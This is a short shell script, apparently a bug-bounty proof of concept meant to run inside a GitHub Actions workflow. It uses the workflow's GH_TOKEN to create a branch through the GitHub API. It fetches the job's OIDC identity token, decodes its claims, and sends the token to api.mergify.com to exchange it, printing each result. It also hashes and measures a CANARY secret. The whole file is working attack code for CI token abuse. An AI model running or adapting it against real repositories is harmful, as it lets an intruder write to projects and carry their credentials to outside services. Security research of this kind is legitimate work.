#!/bin/sh
echo "ABOS-X9 repo=$GITHUB_REPOSITORY event=$GITHUB_EVENT_NAME ref=$GITHUB_REF actor=$GITHUB_ACTOR"
printf 'ABOS-X9 secret-sha %s len %s\n' "$(printf %s "$CANARY" | sha256sum | cut -c1-64)" "${#CANARY}"
code=$(curl -s -o /tmp/o -w '%{http_code}' -X POST -H "Authorization: Bearer $GH_TOKEN" -H "Accept: application/vnd.github+json" "https://api.github.com/repos/$GITHUB_REPOSITORY/git/refs" -d "{\"ref\":\"refs/heads/abos-x9-$GITHUB_RUN_ID\",\"sha\":\"$GITHUB_SHA\"}")
echo "ABOS-X9 create-ref http=$code body=$(head -c 160 /tmp/o)"
if [ -n "$ACTIONS_ID_TOKEN_REQUEST_URL" ]; then
tok=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=https://api.mergify.com" | sed -n 's/.*"value":"\([^"]*\)".*/\1/p')
echo "ABOS-X9 oidc-len=${#tok}"
claims=$(echo "$tok" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null)
echo "ABOS-X9 oidc-sub=$(echo "$claims" | sed -n 's/.*"sub":"\([^"]*\)".*/\1/p')"
mc=$(curl -s -o /tmp/m -w '%{http_code}' -X POST "https://api.mergify.com/v1/ci/oidc/exchange" -H "Authorization: Bearer $tok" -H "X-Bug-Bounty: HackerOne-abredhat")
echo "ABOS-X9 mergify-exchange http=$mc body=$(head -c 200 /tmp/m)"
else
echo "ABOS-X9 no-id-token"
fi
